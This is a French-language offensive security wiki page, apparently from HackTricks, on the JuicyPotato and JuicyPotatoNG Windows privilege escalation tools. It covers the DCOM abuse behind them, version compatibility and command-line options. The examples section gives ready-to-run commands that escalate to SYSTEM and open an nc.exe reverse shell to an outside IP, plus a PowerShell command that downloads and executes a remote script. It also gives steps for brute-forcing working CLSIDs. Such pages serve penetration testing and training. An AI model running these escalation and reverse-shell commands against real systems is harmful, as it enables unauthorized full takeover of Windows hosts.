# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato est obsolète. Il fonctionne généralement sur les versions de Windows jusqu’à Windows 10 1803 / Windows Server 2016. Les modifications apportées par Microsoft à partir de Windows 10 1809 / Server 2019 ont rendu la technique d’origine inopérante. Pour ces versions et les suivantes, envisagez des solutions modernes telles que PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato et d’autres. Consultez la page ci-dessous pour connaître les options et les modalités d’utilisation à jour.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (exploitation des privilèges dorés) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Une version améliorée de_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, avec un peu de jus, c’est-à-dire **un autre outil d’élévation de privilèges locaux, des comptes de service Windows à NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Vous pouvez télécharger juicypotato depuis [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Notes rapides sur la compatibilité

- Fonctionne de manière fiable jusqu’à Windows 10 1803 et Windows Server 2016 lorsque le contexte actuel dispose de SeImpersonatePrivilege ou SeAssignPrimaryTokenPrivilege.
- Rendu inopérant par les renforcements de sécurité de Microsoft dans Windows 10 1809 / Windows Server 2019 et les versions ultérieures. Pour ces versions, privilégiez les solutions de remplacement indiquées ci-dessus.

### Résumé <a href="#summary" id="summary"></a>

[**Extrait du fichier Readme de Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md) **:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) et ses [variantes](https://github.com/decoder-it/lonelypotato) exploitent la chaîne d’élévation de privilèges reposant sur le [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [service](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) qui héberge l’écouteur MiTM sur `127.0.0.1:6666`, et lorsque vous disposez des privilèges `SeImpersonate` ou `SeAssignPrimaryToken`. Lors de l’examen d’une version de Windows, nous avons découvert une configuration où `BITS` était délibérément désactivé et où le port `6666` était occupé.

Nous avons décidé d’armer [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) : **Dites bonjour à Juicy Potato**.

> Pour la théorie, consultez [Rotten Potato - Élévation de privilèges des comptes de service vers SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) et suivez la chaîne de liens et de références.<sup>[[4]](#references)</sup>

Outre `BITS`, plusieurs serveurs COM peuvent être exploités. Ils doivent simplement :

1. pouvoir être instanciés par l’utilisateur actuel, généralement un « utilisateur de service » disposant de privilèges d’emprunt d’identité
2. implémenter l’interface `IMarshal`
3. s’exécuter en tant qu’utilisateur disposant de privilèges élevés (SYSTEM, Administrateur, …)

Après quelques tests, nous avons obtenu et testé une longue liste de [CLSID intéressants](http://ohpe.it/juicy-potato/CLSID/) sur plusieurs versions de Windows.

### Détails croustillants <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato vous permet de :<sup>[[1]](#references)</sup>

- **CLSID cible** _choisissez le CLSID de votre choix._ [_Ici_](http://ohpe.it/juicy-potato/CLSID/) _vous trouverez la liste classée par système d’exploitation._
- **Port d’écoute COM** _définissez le port d’écoute COM de votre choix (au lieu du port 6666 codé en dur dans le marshaling)_
- **Adresse IP d’écoute COM** _liez le serveur à n’importe quelle adresse IP_
- **Mode de création du processus** _selon les privilèges de l’utilisateur usurpé, vous pouvez choisir parmi :_
  - `CreateProcessWithToken` (nécessite `SeImpersonate`)
  - `CreateProcessAsUser` (nécessite `SeAssignPrimaryToken`)
  - `both`
- **Processus à lancer** _lancez un exécutable ou un script si l’exploitation réussit_
- **Arguments du processus** _personnalisez les arguments du processus lancé_
- **Adresse du serveur RPC** _pour une approche discrète, vous pouvez vous authentifier auprès d’un serveur RPC externe_
- **Port du serveur RPC** _utile si vous souhaitez vous authentifier auprès d’un serveur externe et que le pare-feu bloque le port `135`…_
- **Mode TEST** _principalement à des fins de test, par exemple pour tester les CLSID. Il crée le DCOM et affiche l’utilisateur du jeton. Voir_ [_ici pour les tests_](http://ohpe.it/juicy-potato/Test/)

### Utilisation <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Réflexions finales <a href="#final-thoughts" id="final-thoughts"></a>

[**Extrait du fichier Readme de JuicyPotato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts) **:**<sup>[[1]](#references)</sup>

Si l’utilisateur dispose des privilèges `SeImpersonate` ou `SeAssignPrimaryToken`, alors vous êtes **SYSTEM**.

Il est pratiquement impossible d’empêcher l’abus de tous ces serveurs COM. Vous pourriez envisager de modifier les autorisations de ces objets via `DCOMCNFG`, mais bon courage : ce sera difficile.

La véritable solution consiste à protéger les comptes et les applications sensibles qui s’exécutent sous les comptes `* SERVICE`. L’arrêt de `DCOM` empêcherait certainement cette exploitation, mais pourrait avoir de graves conséquences sur le système d’exploitation sous-jacent.

De : [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 et versions ultérieures)

JuicyPotatoNG réintroduit une élévation locale de privilèges de type JuicyPotato sur les versions modernes de Windows en combinant :<sup>[[2]](#references)</sup>
- La résolution DCOM OXID vers un serveur RPC local sur un port choisi, évitant ainsi l’ancien écouteur codé en dur à l’adresse 127.0.0.1:6666.
- Un hook SSPI permettant de capturer et d’usurper l’authentification SYSTEM entrante sans nécessiter RpcImpersonateClient, ce qui permet également d’utiliser CreateProcessAsUser lorsque seul le privilège SeAssignPrimaryTokenPrivilege est présent.
- Astuces pour satisfaire aux contraintes d’activation DCOM (par exemple, l’ancienne exigence du groupe INTERACTIVE pour cibler les classes PrintNotify / ActiveX Installer Service).

Notes importantes (comportement évolutif selon les versions) :<sup>[[2]](#references)</sup>
- Septembre 2022 : la technique initiale fonctionnait sur les versions prises en charge de Windows 10/11 et de Windows Server à l’aide de l’« astuce INTERACTIVE ».
- Mise à jour de janvier 2023 des auteurs : Microsoft a ensuite bloqué l’astuce INTERACTIVE. Un autre CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) rétablit l’exploitation, mais uniquement sous Windows 11 / Server 2022, selon leur publication.

Utilisation de base (d’autres options sont disponibles dans l’aide) :

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Si vous ciblez Windows 10 1809 / Server 2019, où JuicyPotato classique est corrigé, privilégiez les solutions de remplacement indiquées en haut (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, etc.). NG peut être utile dans certains cas, selon la version et l’état des services.

## <span class="translation-source-anchor" id="examples"></span>Exemples

Remarque : consultez [cette page](https://ohpe.it/juicy-potato/CLSID/) pour obtenir la liste des CLSID à essayer.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Obtenir un shell inversé avec nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Shell inversé PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Lancer une nouvelle invite de commandes (si vous avez accès via RDP)

![Shell inversé PowerShell - Lancer une nouvelle invite de commandes (si vous avez accès via RDP) : Lancer une nouvelle invite de commandes (si vous avez accès via RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problèmes liés aux CLSID

Souvent, le CLSID utilisé par défaut par JuicyPotato **ne fonctionne pas** et l’exploit échoue. Il faut généralement plusieurs tentatives pour trouver un **CLSID fonctionnel**. Pour obtenir la liste des CLSID à essayer pour un système d’exploitation donné, consultez cette page :

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Vérifier les CLSID**

Vous aurez d’abord besoin de quelques exécutables, en plus de juicypotato.exe.

Téléchargez [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) et chargez-le dans votre session PS, puis téléchargez et exécutez [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Ce script créera une liste de CLSID potentiels à tester.

Téléchargez ensuite [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(modifiez le chemin d’accès à la liste de CLSID et à l’exécutable juicypotato), puis exécutez-le. Le script essaiera chaque CLSID et **lorsque le numéro de port change, cela signifie que le CLSID a fonctionné**.

**Vérifiez** les CLSID fonctionnels **avec le paramètre -c**

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Fichier README de Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Donner une seconde chance à JuicyPotato : JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Page du projet Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Élévation de privilèges des comptes de service à SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
